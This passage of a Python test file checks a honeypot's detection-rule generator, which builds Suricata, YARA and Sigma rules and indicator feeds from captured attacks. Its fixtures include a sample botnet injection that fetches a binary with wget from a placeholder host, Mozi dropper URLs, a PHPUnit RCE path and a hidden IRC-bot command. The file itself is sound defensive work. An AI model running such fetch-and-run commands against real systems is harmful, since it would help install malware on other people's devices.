        self.assertTrue(ln.startswith('alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"UNINVITED exploit request PHPUnit eval-stdin RCE"; '))
        self.assertIn(f'http.method; content:"POST"; http.uri; content:"{PHPUNIT}"; fast_pattern;', ln)
        self.assertIn('http.request_body; content:"phpunit_probe_marker";', ln)
        self.assertIn("reference:cve,2017-9841;", ln)
        self.assertIn("classtype:web-application-attack;", ln)
        self.assertRegex(ln, r"sid:9[1-8]\d{5}; rev:1; metadata:first_seen 2025_12_06, last_seen 2025_12_06, count 6, sources 3, ")
        self.assertTrue(ln.endswith(";)"))

    def test_the_dropper_rule(self):
        ln = self.dropper
        self.assertTrue(ln.startswith("alert http $HOME_NET any -> $EXTERNAL_NET 43777 ("))
        self.assertIn('http.host; content:"203.0.113.9"; startswith; endswith; http.uri; content:"/Mozi.a"; startswith; endswith;', ln)
        self.assertIn('msg:"UNINVITED dropper retrieval Mozi from 203[.]0[.]113[.]9";', ln)
        self.assertIn("classtype:trojan-activity;", ln)
        self.assertIn("count 7, sources 2", ln)

    def test_sids_are_stable_and_unique(self):
        again = D.suricata_rules(record(), self.gate, site="example.org")
        self.assertEqual(self.lines, again)
        more = record()
        more["droppers"].append({**more["droppers"][0], "url": "http://203.0.113.77/a.arm", "host": "203.0.113.77", "port": 80})
        both = D.suricata_rules(more, self.gate, site="example.org")
        self.assertLessEqual(set(self.lines), set(both))
        self.assertEqual(D.check_suricata(D.suricata_text(more, self.gate)), [])

    def test_thresholds_and_the_url_list_rule(self):
        two = record(senders=SENDERS[:2])
        self.assertFalse([ln for ln in D.suricata_rules(two, self.gate) if "exploit" in ln])
        self.assertTrue([ln for ln in D.suricata_rules(two, self.gate, min_sources=2) if "exploit" in ln])
        one = record()
        one["droppers"][0]["sources"] = [SENDERS[0]]
        self.assertFalse([ln for ln in D.suricata_rules(one, self.gate) if "dropper" in ln])
        one["droppers"][0]["self_hosted"] = True
        self.assertTrue([ln for ln in D.suricata_rules(one, self.gate) if "dropper" in ln])
        tls = record()
        tls["droppers"][0].update(url="https://203.0.113.9/Mozi.a", scheme="https", port=443)
        self.assertFalse([ln for ln in D.suricata_rules(tls, self.gate) if "dropper" in ln])

    def test_generic_probes_and_trivial_paths_make_no_rule(self):
        rec = D.empty_record()
        for ip in SENDERS:
            rec["http"].append({"exploit": "Root Fingerprint", "method": "GET", "path": "/", "agent": "", "payload": "",
                                "ip": ip, "first_ts": T0, "last_ts": T0, "count": 1})
            rec["http"].append({"exploit": "Shell Command Injection", "method": "GET", "path": "/login", "agent": "",
                                "payload": "", "ip": ip, "first_ts": T0, "last_ts": T0, "count": 1})
        self.assertEqual(D.suricata_rules(rec, self.gate), [])

    def test_a_weak_path_uses_the_common_start_of_the_target(self):
        rec = D.empty_record()
        for n, ip in enumerate(SENDERS):
            rec["http"].append({"exploit": "Shell Command Injection", "method": "GET", "agent": "botnet-probe/2.1", "payload": "",
                                "path": f"/cgi?cmd=cd+/tmp;rm+-rf+arm7;wget+http://203.0.113.{n + 1}/arm7", "ip": ip,
                                "first_ts": T0, "last_ts": T0, "count": 1})
        (ln,) = D.suricata_rules(rec, self.gate)
        self.assertIn('http.uri; content:"/cgi?cmd=cd+/tmp|3B|rm+-rf+arm7|3B|wget+"; fast_pattern;', ln)
        self.assertIn('http.user_agent; content:"botnet-probe/2.1";', ln)
        self.assertNotIn("203.0.113.", ln)

    def test_content_escaping(self):
        self.assertEqual(D.suricata_content('a"b;c:d\\e|f\r\n'), "a|22|b|3B|c|3A|d|5C|e|7C|f|0D 0A|")


class SuricataGate(unittest.TestCase):
    GOOD = ('alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"UNINVITED exploit request Example"; flow:established,to_server; '
            'http.method; content:"GET"; http.uri; content:"/vendor/x/eval-stdin.php"; fast_pattern; classtype:web-application-attack; '
            "sid:9100001; rev:1; metadata:first_seen 2026_12_01, count 4;)")

    def test_a_good_rule(self):
        self.assertEqual(D.suricata_problems(self.GOOD), [])

    def test_what_is_rejected(self):
        cases = {
            "header": self.GOOD.replace("alert http", "alarm http"),
            "tokenise": self.GOOD.replace('"GET";', '"GET;'),
            "tokenise ": self.GOOD.replace("count 4;)", "count 4)"),
            "unknown keyword": self.GOOD.replace("fast_pattern;", "fast_patern;"),
            "UNINVITED": self.GOOD.replace("UNINVITED ", ""),
            "private range": self.GOOD.replace("sid:9100001", "sid:2000001"),
            "rev is not 1": self.GOOD.replace("rev:1", "rev:3"),
            "exactly one sid": self.GOOD.replace("sid:9100001; ", ""),
            "first_seen and count": self.GOOD.replace("first_seen 2026_12_01, ", ""),
            "malformed": self.GOOD.replace("eval-stdin.php", "eval|2|stdin"),
            "trivial": self.GOOD.replace("/vendor/x/eval-stdin.php", "/"),
            "trivial ": self.GOOD.replace("/vendor/x/eval-stdin.php", "/index.php"),
            "trivial  ": self.GOOD.replace("/vendor/x/eval-stdin.php", "/a.sh"),
            "lower case": self.GOOD.replace("http.uri;", "http.host;").replace("/vendor/x/eval-stdin.php", "Example.COM"),
            "takes no value": self.GOOD.replace("fast_pattern;", "fast_pattern:only;"),
        }
        for want, line in cases.items():
            problems = D.suricata_problems(line)
            self.assertTrue(any(want.strip() in p for p in problems), (want, problems))

    def test_the_file_check(self):
        self.assertEqual(D.check_suricata("# a comment\n\n" + self.GOOD + "\n"), [])
        self.assertTrue(any("twice" in p for p in D.check_suricata(self.GOOD + "\n" + self.GOOD + "\n")))
        self.assertEqual(D.check_suricata(D.suricata_text(record(), doc_gate())), [])


# ----------------------------------------------------------------------------- YARA

class Yara(unittest.TestCase):
    def setUp(self):
        self.gate = doc_gate()
        self.text = D.yara_text(record(), self.gate, site="example.org")

    def test_the_rule(self):
        self.assertEqual(D.check_yara(self.text), [])
        self.assertIn('import "hash"\n', self.text)
        self.assertRegex(self.text, r"rule UNINVITED_Mozi_[0-9a-f]{8}\n\{\n    meta:\n")
        self.assertIn(f'hash.sha256(0, filesize) == "{SHA}"', self.text)
        self.assertIn('$s1 = "TSource Engine Query" ascii', self.text)
        self.assertIn("uint32(0) == 0x464c457f and filesize < 8MB and 3 of ($s*)", self.text)
        self.assertIn('reference = "https://example.org/intel/malware"', self.text)

    def test_libc_noise_is_never_a_string(self):
        for noise in ("libc.so.6", "malloc", "__libc_start_main"):
            self.assertNotIn(f'"{noise}"', self.text)
            self.assertFalse(D.yara_string_ok(noise))
        for noise in ("GLIBC_2.34", "GCC: (GNU) 9.3.0", "/lib/ld-musl-mips.so.1", "short", "aaaaaaaa", "tab\there x"):
            self.assertFalse(D.yara_string_ok(noise), noise)
        self.assertTrue(D.yara_string_ok("dvrHelper_kill_all"))

    def test_at_most_eight_strings_shared_by_the_cluster(self):
        rec = record()
        rec["artifacts"][0]["strings"] = [f"distinct_marker_string_{i:02d}" for i in range(20)] + ["only_in_first_sample"]
        rec["artifacts"].append({**rec["artifacts"][0], "sha256": "ef56" * 16,
                                 "strings": [f"distinct_marker_string_{i:02d}" for i in range(20)]})
        text = D.yara_text(rec, self.gate)
        self.assertEqual(text.count(" ascii\n"), 8)
        self.assertNotIn("only_in_first_sample", text)
        self.assertEqual(text.count("hash.sha256("), 2)
        self.assertEqual(text.count("\nrule "), 1)
        self.assertIn("6 of ($s*)", text)
        self.assertEqual(D.check_yara(text), [])

    def test_no_family_clusters_by_shared_strings_and_a_bare_hash_still_makes_a_rule(self):
        rec = D.empty_record()
        strings = ["alpha_marker_one", "beta_marker_two", "gamma_marker_three", "delta_marker_four"]
        for n, sha in enumerate(("11aa" * 16, "22bb" * 16, "33cc" * 16)):
            rec["artifacts"].append({"sha256": sha, "size": 9, "kind": "elf", "arch": "arm", "family": "",
                                     "strings": strings if n < 2 else [], "sources": [SENDERS[n]], "first_ts": T0, "last_ts": T0})
        text = D.yara_text(rec, self.gate)
        self.assertEqual(text.count("\nrule UNINVITED_Artifact_"), 2)
        self.assertEqual(D.check_yara(text), [])
        self.assertEqual(text.count("strings:"), 1)

    def test_no_artifacts_no_rules(self):
        text = D.yara_text(D.empty_record(), self.gate)
        self.assertNotIn("rule ", text.split("\n", 3)[3])
        self.assertEqual(D.check_yara(text), [])

    def test_the_gate(self):
        rule = self.text[self.text.index("rule UNINVITED"):]
        self.assertEqual(D.yara_problems(rule), [])
        cases = {
            "brace": rule.rstrip()[:-1],
            "no condition": rule[:rule.index("    condition:")] + "}\n",
            "valid name": rule.replace("rule UNINVITED_Mozi", "rule 9bad"),
            "does not parse": rule.replace('$s1 = "TSource Engine Query" ascii', "$s1 = TSource"),
            "left open": rule.replace('Query" ascii', "Query ascii"),
            "defined twice": rule.replace("$s2 =", "$s1 ="),
            "libc noise": rule.replace("dvrHelper_kill_all", "__libc_start_main"),
            "more strings": rule.replace("3 of ($s*)", "9 of ($s*)"),
            "malformed": rule.replace(SHA, "nothex"),
        }
        for want, text in cases.items():
            problems = D.yara_problems(text)
            self.assertTrue(any(want in p for p in problems), (want, problems))
        weak = ('rule UNINVITED_Weak_00000000\n{\n    strings:\n        $s1 = "only_one_string_here" ascii\n'
                "    condition:\n        any of them\n}\n")
        self.assertTrue(any("trivial" in p for p in D.yara_problems(weak)))
        self.assertTrue(any("import" in p for p in D.check_yara(rule)))
        self.assertTrue(any("twice" in p for p in D.yara_problems(rule + rule)))


# ----------------------------------------------------------------------------- indicators

class Indicators(unittest.TestCase):
    def setUp(self):
        self.gate = doc_gate()
        self.rows = D.indicators(record(), self.gate)
        self.by = {(r["type"], r["value"]): r for r in self.rows}

    def test_fields(self):
        row = self.by[("url", "http://203.0.113.5/wget.sh")]
        self.assertEqual((row["defanged"], row["sources"], row["sightings"], row["evidence"]),
                         ("hxxp://203[.]0[.]113[.]5/wget.sh", 3, 3, ["command"]))
        self.assertEqual((row["first_seen"], row["last_seen"]), ("2025-12-06T05:46:40Z", "2025-12-06T05:50:00Z"))
        self.assertEqual(self.by[("wallet", XMR)]["currency"], "XMR")
        self.assertEqual(self.by[("pool", "pool.example.com:3333")]["sources"], 3)
        self.assertIn(("ssh-key", iocs.ssh_keys(KEY)[0]["value"]), self.by)

    def test_two_senders_or_attached(self):
        rec = record(senders=SENDERS[:1])
        rows = {(r["type"], r["value"]): r for r in D.indicators(rec, self.gate)}
        self.assertNotIn(("url", "http://203.0.113.5/wget.sh"), rows)
        self.assertEqual(rows[("hash", SHA)]["evidence"], ["artifact"])              # attached to an artifact
        self.assertEqual(rows[("url", "http://203.0.113.9:43777/Mozi.a")]["evidence"], ["dropper"])
        self.assertEqual(rows[("url", "http://203.0.113.9:43777/Mozi.a")]["sources"], 2)
        self.assertIn(("url", "http://203.0.113.5/wget.sh"), {(r["type"], r["value"]) for r in D.indicators(rec, self.gate, min_sources=1)})

    def test_a_single_sender_download_url_is_not_attached(self):
        rec = record(senders=SENDERS[:1])
        rec["droppers"][0]["sources"] = [SENDERS[0]]
        self.assertNotIn("Mozi.a", json.dumps(D.indicators(rec, self.gate)))

    def test_indicators_inside_artifact_strings(self):
        rec = record()
        rec["artifacts"][0]["strings"].append("GET http://203.0.113.44/report.php HTTP/1.0")
        rows = {(r["type"], r["value"]): r for r in D.indicators(rec, self.gate)}
        self.assertEqual(rows[("url", "http://203.0.113.44/report.php")]["evidence"], ["artifact"])

    def test_stored_fetch_urls_are_read_defanged(self):
        rec = D.empty_record()
        for ip in SENDERS[:2]:
            rec["commands"].append({"ts": T0, "ip": ip, "cmd": "sh run", "os": "linux", "family": "",
                                    "fetch": ["hxxp://203[.]0[.]113[.]61/b.sh"]})
        rows = D.indicators(rec, self.gate)
        self.assertEqual([(r["value"], r["evidence"]) for r in rows if r["type"] == "url"],
                         [("http://203.0.113.61/b.sh", ["fetch"])])

    def test_json_and_csv(self):
        doc = json.loads(D.indicators_json(self.rows, site="example.org"))
        self.assertEqual(doc["count"], len(self.rows))
        self.assertEqual(doc["indicators"][0]["sources"], 3)
        lines = D.indicators_csv(self.rows).split("\n")
        self.assertEqual(lines[0], "type,value,defanged,first_seen,last_seen,sources,sightings,evidence")
        self.assertEqual(len(lines), len(self.rows) + 2)
        self.assertNotIn("\r", D.indicators_csv(self.rows))
        formula = [{"type": "file", "value": "=cmd|x", "defanged": "=cmd|x", "first_seen": None, "last_seen": None,
                    "sources": 2, "sightings": 2, "evidence": ["command"]}]
        self.assertIn("'=cmd|x", D.indicators_csv(formula))


# ----------------------------------------------------------------------------- determinism and the whole build

class Build(unittest.TestCase):
    def test_same_input_same_bytes(self):
        a, b = D.build(record(), doc_gate(), site="example.org"), D.build(record(), doc_gate(), site="example.org")
        self.assertEqual(a, b)
        shuffled = record()
        for key in ("commands", "http", "droppers", "artifacts"):
            shuffled[key].reverse()
        c = D.build(shuffled, doc_gate(), site="example.org")
        for name in ("sigma.yml", "suricata.rules", "yara.yar", "indicators.json", "indicators.csv"):
            self.assertEqual(a[name], c[name], name)
            self.assertNotIn("\r", a[name])
            self.assertNotIn("\u2014", a[name])

    def test_nothing_in_the_output_depends_on_the_clock(self):
        a = D.build(record(), doc_gate())
        real = time.time
        time.time = lambda: real() + 10 * 86400
        try:
            self.assertEqual(a, D.build(record(), doc_gate()))
        finally:
            time.time = real

    def test_summary_and_one_file_per_rule(self):
        out = D.build(record(), doc_gate(), site="example.org")
        self.assertEqual(out["summary"]["sigma"], len(out["sigma"]))
        self.assertEqual((out["summary"]["suricata"], out["summary"]["yara"]), (2, 1))
        for name, text in out["sigma"].items():
            self.assertRegex(name, r"^(linux|windows)-[a-z0-9-]+-[0-9a-f]{8}\.yml$")
            self.assertEqual(D.check_sigma(text, "example.org"), [])

    def test_an_empty_record(self):
        out = D.build(D.empty_record(), doc_gate())
        self.assertEqual(out["summary"]["sigma"] + out["summary"]["suricata"] + out["summary"]["yara"], 0)
        self.assertEqual(json.loads(out["indicators.json"])["indicators"], [])

    def test_urls_in_text_for_people_are_defanged_and_never_links(self):
        out = D.build(record(), doc_gate(), site="example.org")
        import re
        for name in ("sigma.yml", "yara.yar"):
            links = set(re.findall(r"https?://[^\s'\"]+", out[name]))
            self.assertTrue(all(u.startswith("https://example.org/") for u in links), links)
        for line in out["suricata.rules"].splitlines():
            self.assertNotRegex(line, r"https?://")
            if line.startswith("alert"):
                self.assertNotIn("203.0.113.9", line.split('msg:"')[1].split('"')[0])


# ----------------------------------------------------------------------------- the database, the CLI, the feed

class WithStore(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.db = os.path.join(self.dir, "t.db")
        self.store = Store(self.db)
        self.now = int(time.time())
        for n, ip in enumerate((*SENDERS, HIDDEN, PRIVATE)):
            for line in LINES:
                k = Knock(proto="TNET", ip=ip, port=23, ts=self.now - 3600 + n)
                k.detail = {"shell": [{"cmd": line, "out": "", "honey": False, "prompt": "$ ", "intents": [], "fetch": [],
                                       "persist": [], "reuse": False, "reuse_label": ""}]}
                if "busybox" in line:
                    k.detail["family"] = "PBOC"
                if line in (WIN_MD, WIN_PS):
                    k.proto, k.port = "IIS", 80
                    k.detail["emulated"] = "nemesiis-vulnerable"
                self.store.record(k)
            k = Knock(proto="HTTP", ip=ip, port=80, ts=self.now - 1800 + n)
            k.detail = {"method": "POST", "path": PHPUNIT, "agent": "", "exploit": "PHPUnit eval-stdin RCE"}
            self.store.record(k)

    def tearDown(self):
        self.store.close()

    def load(self):
        con = sqlite3.connect(f"file:{self.db}?mode=ro", uri=True)
        try:
            return D.load(con, self.now - 86400, self.now + 1)
        finally:
            con.close()


class Load(WithStore):
    def test_the_record_without_the_new_tables(self):
        con = sqlite3.connect(self.db)
        tables = {r[0] for r in con.execute("SELECT name FROM sqlite_master WHERE type='table'")}
        con.close()
        rec = self.load()
        self.assertEqual(len(rec["commands"]), 5 * len(LINES))
        self.assertEqual({c["os"] for c in rec["commands"] if c["cmd"] in (WIN_MD, WIN_PS)}, {"windows"})
        self.assertEqual({c["family"] for c in rec["commands"] if c["cmd"] == MARKER}, {"PBOC"})
        self.assertEqual({(r["exploit"], r["path"]) for r in rec["http"]}, {("PHPUnit eval-stdin RCE", PHPUNIT)})
        if "artifacts" not in tables:
            self.assertEqual(rec["artifacts"], [])
        out = D.build(rec, doc_gate())
        self.assertIn("linux|family|PBOC", out["sigma.yml"])
        self.assertIn("PHPUnit", out["suricata.rules"])

    def test_the_new_tables_and_keys_when_present(self):
        self.store.close()
        con = sqlite3.connect(self.db)
        have = {r[0] for r in con.execute("SELECT name FROM sqlite_master WHERE type='table'")}
        if "artifacts" not in have:
            con.execute("CREATE TABLE artifacts (sha256 TEXT PRIMARY KEY, size INTEGER, kind TEXT, arch TEXT, strings TEXT, "
                        "sources TEXT, family TEXT)")
        if "cmd_repeats" not in have:
            con.execute("CREATE TABLE cmd_repeats (ip TEXT, cmd_sha TEXT, cmd TEXT, count INTEGER)")
        cols = [r[1] for r in con.execute("PRAGMA table_info(artifacts)")]
        row = {"sha256": SHA, "size": 10, "kind": "elf", "arch": "mips", "family": "Mozi", "sources": json.dumps([SENDERS[0]]),
               "first_ts": self.now - 90, "last_ts": self.now - 80, "count": 1, "paths": "[]", "how": "echo", "proto": "TNET",
               "strings": json.dumps(["dvrHelper_kill_all", "TSource Engine Query", "POST /cdn-cgi/ HTTP", "libc.so.6"])}
        use = [c for c in cols if c in row]
        con.execute(f"INSERT OR REPLACE INTO artifacts ({', '.join(use)}) VALUES ({', '.join('?' for _ in use)})", [row[c] for c in use])
        rcols = [r[1] for r in con.execute("PRAGMA table_info(cmd_repeats)")]
        for ip in SENDERS:
            vals = {"ip": ip, "cmd_sha": "x" + ip, "cmd": "/usr/bin/perl /dev/shm/.ircbot_runner --hide", "count": 40,
                    "proto": "TNET", "first_ts": self.now - 500, "last_ts": self.now - 50}
            ruse = [c for c in rcols if c in vals]
            con.execute(f"INSERT INTO cmd_repeats ({', '.join(ruse)}) VALUES ({', '.join('?' for _ in ruse)})", [vals[c] for c in ruse])
        con.execute("INSERT INTO knocks (ts, proto, ip, port, detail) VALUES (?, 'TNET', ?, 23, ?)",
                    (self.now - 60, SENDERS[1], json.dumps({"known": True, "artifacts": [
                        {"path": "/tmp/a", "sha256": SHA, "size": 10, "kind": "elf", "arch": "mips"},
                        {"path": "/tmp/b", "sha256": "77ee" * 16, "size": 3, "kind": "script", "arch": ""}, "junk", {"sha256": 5}]})))
        con.commit()
        con.close()
        self.store = Store(self.db)
        rec = self.load()
        arts = {a["sha256"]: a for a in rec["artifacts"]}
        self.assertEqual(arts[SHA]["sources"], sorted(SENDERS[:2]))
        self.assertEqual(arts[SHA]["family"], "Mozi")
        self.assertEqual(arts["77ee" * 16]["sources"], [SENDERS[1]])
        out = D.build(rec, doc_gate())
        self.assertIn("UNINVITED_Mozi_", out["yara.yar"])
        self.assertIn("77ee" * 16, out["yara.yar"])
        self.assertIn(".ircbot_runner --hide", out["sigma.yml"])

    def test_odd_rows_do_not_break_the_read(self):
        con = sqlite3.connect(self.db)
        for detail in ("not json", '{"shell": "text"}', '{"shell": [1, {"cmd": 5}, {"cmd": ""}]}', '{"nemesiis": {"commands": [3]}}',
                       '{"artifacts": "x"}', '["shell"]'):
            con.execute("INSERT INTO knocks (ts, proto, ip, port, detail) VALUES (?, 'HTTP', '192.0.2.99', 80, ?)", (self.now - 5, detail))
        con.commit()
        con.close()
        self.assertEqual(len(self.load()["commands"]), 5 * len(LINES))

    def test_a_database_with_no_tables(self):
        con = sqlite3.connect(":memory:")
        self.assertEqual(D.load(con, 0, 10), D.empty_record())
        con.close()

    def test_the_read_is_read_only(self):
        before = os.path.getsize(self.db), os.path.getmtime(self.db)
        D.from_database(self.db, doc_gate(), now=self.now)
        self.assertEqual(before, (os.path.getsize(self.db), os.path.getmtime(self.db)))


class Cli(WithStore):
    def run_cli(self, *extra):
        out = os.path.join(self.dir, "out")
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(io.StringIO()):
            code = cli.main(["--db", self.db, "--out", out, "--now", str(self.now), *extra], gate=doc_gate())
        return code, out, buf.getvalue()

    def test_it_writes_every_file_and_a_summary(self):
        code, out, printed = self.run_cli("--days", "30")
        self.assertEqual(code, 0)
        sigma = sorted(os.listdir(os.path.join(out, "sigma")))
        self.assertGreater(len(sigma), 5)
        for name in sigma:
            with open(os.path.join(out, "sigma", name), "rb") as fh:
                data = fh.read()
            self.assertNotIn(b"\r", data)
            self.assertEqual(D.check_sigma(data.decode(), "example.org"), [])
        for rel, check in (("suricata/uninvited.rules", D.check_suricata), ("yara/uninvited.yar", D.check_yara)):
            with open(os.path.join(out, *rel.split("/")), "rb") as fh:
                data = fh.read()
            self.assertNotIn(b"\r", data)
            self.assertEqual(check(data.decode()), [])
        with open(os.path.join(out, "indicators.json"), encoding="utf-8") as fh:
            doc = json.load(fh)
        self.assertIn("http://203.0.113.5/wget.sh", [i["value"] for i in doc["indicators"]])
        with open(os.path.join(out, "indicators.csv"), "rb") as fh:
            self.assertTrue(fh.read().startswith(b"type,value,defanged,"))
        self.assertIn(f"sigma: {len(sigma)} rules", printed)
        self.assertIn("suricata: 1 rules", printed)
        self.assertIn("Review before alerting or blocking", printed)
        for name in [*sigma, "../indicators.json", "../suricata/uninvited.rules"]:
            with open(os.path.join(out, "sigma", name), encoding="utf-8") as fh:
                text = fh.read()
            for bad in (HIDDEN, "198.51.100.", PRIVATE):
                self.assertNotIn(bad, text)

    def test_twice_gives_the_same_bytes_and_stale_rules_go(self):
        _code, out, _ = self.run_cli()
        stale = os.path.join(out, "sigma", "linux-old-rule-00000000.yml")
        with open(stale, "w", encoding="utf-8") as fh:
            fh.write("x")

        def snapshot():
            got = {}
            for root, _dirs, names in os.walk(out):
                for n in names:
                    with open(os.path.join(root, n), "rb") as fh:
                        got[os.path.relpath(os.path.join(root, n), out)] = fh.read()
            return got
        self.run_cli()
        first = snapshot()
        self.run_cli()
        self.assertEqual(first, snapshot())
        self.assertFalse(os.path.exists(stale))

    def test_thresholds_and_window(self):
        _code, out, printed = self.run_cli("--min-sources", "4")
        self.assertIn("sigma: 0 rules", printed)
        self.assertEqual(os.listdir(os.path.join(out, "sigma")), [])
        self.store.close()
        con = sqlite3.connect(self.db)
        con.execute("UPDATE knocks SET ts = ts - 40 * 86400")
        con.commit()
        con.close()
        self.store = Store(self.db)
        _code, _out, printed = self.run_cli("--days", "30")
        self.assertIn("sigma: 0 rules", printed)
        _code, _out, printed = self.run_cli("--days", "60")
        self.assertNotIn("sigma: 0 rules", printed)

    def test_with_a_config_file_the_real_gate_applies(self):
        cfg = os.path.join(self.dir, "c.yaml")
        with open(cfg, "w", encoding="utf-8") as fh:
            yaml.safe_dump({"dashboard": {"hide": [HIDDEN]}, "site": {"url": "https://intel.example.net"}}, fh)
        out = os.path.join(self.dir, "out2")
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(cli.main(["--db", self.db, "--out", out, "--config", cfg, "--now", str(self.now)]), 0)
        with open(os.path.join(out, "suricata", "uninvited.rules"), encoding="utf-8") as fh:
            self.assertIn("reference:url,intel.example.net/intel/exploits;", fh.read())
        with open(os.path.join(out, "indicators.json"), encoding="utf-8") as fh:
            text = fh.read()
        self.assertNotIn("203.0.113.5", text)         # the unchanged gate lists public addresses only
        self.assertIn("pool.example.com", text)

    def test_a_missing_database(self):
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(cli.main(["--db", os.path.join(self.dir, "none.db"), "--out", self.dir]), 2)


class Feed(WithStore):
    NAMES = ("detections/sigma.yml", "detections/suricata.rules", "detections/yara.yar", "detections/indicators.json")

    def cache(self):
        cache = FeedCache(self.db)
        cache.hide([HIDDEN])
        cache._publishable = lambda ip, rdns=None: cache._never_named_ok(ip)       # see the module docstring
        return cache

    def app(self, cache, feeds_cfg=None):
        raw = {"database": self.db, "services": [{"proto": "SSH", "port": 22}], "site": {}, "dashboard": {"hide": [HIDDEN]}}
        if feeds_cfg is not None:
            raw["feeds"] = feeds_cfg
        cfg = Config(raw)
        return TestClient(build_app(cfg, self.store, Hub(cfg, self.store), cache))

    def test_off_by_default(self):
        for name in self.NAMES:
            self.assertNotIn(name, NAMES)
        self.assertIsNone(D.options(None))
        for value in (False, "true", 1, "yes", None):
            self.assertIsNone(D.options({"detections": value}), value)
        for feeds_cfg in (None, {}, {"detections": False}, {"detections": "true"}):
            cache = self.cache()
            client = self.app(cache, feeds_cfg)
            cache.refresh()
            self.assertFalse(getattr(cache, "detections", None))
            self.assertFalse([n for n in cache.files if n.startswith("detections/")])
            for name in self.NAMES:
                self.assertEqual(client.get(f"/feed/{name}").status_code, 404, (feeds_cfg, name))
            self.assertEqual(client.get("/feed/attackers-7d.txt").status_code, 200)

    def test_on(self):
        cache = self.cache()
        client = self.app(cache, {"detections": True})
        self.assertEqual(cache.detections, {"min_sources": 3, "days": 30})
        self.assertEqual(client.get("/feed/detections/sigma.yml").status_code, 503)        # known, not built yet
        cache.refresh()
        got = {name: client.get(f"/feed/{name}") for name in self.NAMES}
        for name, r in got.items():
            self.assertEqual(r.status_code, 200, name)
            self.assertTrue(r.headers["etag"].startswith('"'))
            self.assertIn("last-modified", r.headers)
            self.assertIn("max-age=", r.headers["cache-control"])
            self.assertEqual(r.headers["x-content-type-options"], "nosniff")
            for bad in (HIDDEN, "198.51.100.", PRIVATE):
                self.assertNotIn(bad, r.text, (name, bad))
        self.assertTrue(got["detections/sigma.yml"].headers["content-type"].startswith("text/plain"))
        self.assertTrue(got["detections/indicators.json"].headers["content-type"].startswith("application/json"))
        self.assertEqual(D.check_sigma(got["detections/sigma.yml"].text, "example.org"), [])
        self.assertIn("linux|family|PBOC", got["detections/sigma.yml"].text)
        self.assertEqual(D.check_suricata(got["detections/suricata.rules"].text), [])
        self.assertIn("UNINVITED exploit request PHPUnit eval-stdin RCE", got["detections/suricata.rules"].text)
        self.assertEqual(D.check_yara(got["detections/yara.yar"].text), [])
        values = [i["value"] for i in got["detections/indicators.json"].json()["indicators"]]
        self.assertIn("http://203.0.113.5/wget.sh", values)
        self.assertEqual(client.get("/feed/detections/indicators.csv").status_code, 404)

    def test_the_same_caching_as_the_other_lists(self):
        cache = self.cache()
        client = self.app(cache, {"detections": True})
        cache.refresh()
        first = {n: (cache.files[n].etag, cache.files[n].body) for n in self.NAMES}
        stamp = cache.files["detections/sigma.yml"].modified
        cache.files["detections/sigma.yml"].modified = stamp - 1000
        cache.refresh()
        self.assertEqual(first, {n: (cache.files[n].etag, cache.files[n].body) for n in self.NAMES})
        self.assertEqual(cache.files["detections/sigma.yml"].modified, stamp - 1000)      # unchanged content keeps its time
        etag = first["detections/sigma.yml"][0]
        self.assertEqual(client.get("/feed/detections/sigma.yml", headers={"If-None-Match": etag}).status_code, 304)

    def test_settings_and_a_failed_build(self):
        self.assertEqual(D.options({"detections": True, "detections_min_sources": 5, "detections_days": 7}), {"min_sources": 5, "days": 7})
        self.assertEqual(D.options({"detections": True, "detections_min_sources": 1, "detections_days": "x"}), {"min_sources": 2, "days": 30})
        cache = self.cache()
        self.assertTrue(D.enable(cache, {"detections": True, "detections_min_sources": 4}))
        cache.refresh()
        self.assertIn(b"0 rules", cache.files["detections/sigma.yml"].body[:120])
        self.assertTrue(D.enable(cache, {"detections": True}))
        cache.refresh()
        good = cache.files["detections/sigma.yml"].body
        self.assertIn(b"PBOC", good)
        real, D.feed_files = D.feed_files, lambda *a: 1 / 0
        try:
            with self.assertLogs("uninvited.feeds", level="ERROR"):
                cache.refresh()
        finally:
            D.feed_files = real
        self.assertEqual(cache.files["detections/sigma.yml"].body, good)       # the last good file stays
        self.assertIn("attackers-7d.txt", cache.files)

    def test_the_unchanged_gate_in_the_feed(self):
        cache = FeedCache(self.db)
        D.enable(cache, {"detections": True})
        cache.hide([HIDDEN])
        cache.refresh()
        for name in self.NAMES:
            body = cache.files[name].body.decode()
            for bad in (HIDDEN, "198.51.100.", PRIVATE, "203.0.113.5"):
                self.assertNotIn(bad, body, (name, bad))


class Docs(unittest.TestCase):
    def test_the_document_and_the_modules_have_no_em_dash_and_lf_only(self):
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        for rel in ("uninvited/iocs.py", "uninvited/detections.py", "tools/detections.py", "docs/detections.md",
                    "tests/test_stage97_detections.py"):
            with open(os.path.join(root, rel), "rb") as fh:
                data = fh.read()
            self.assertNotIn(b"\r", data, rel)
            self.assertNotIn(b"\xe2\x80\x94", data, rel)
            self.assertNotIn(b"10." b"8.", data, rel)


if __name__ == "__main__":
    unittest.main()
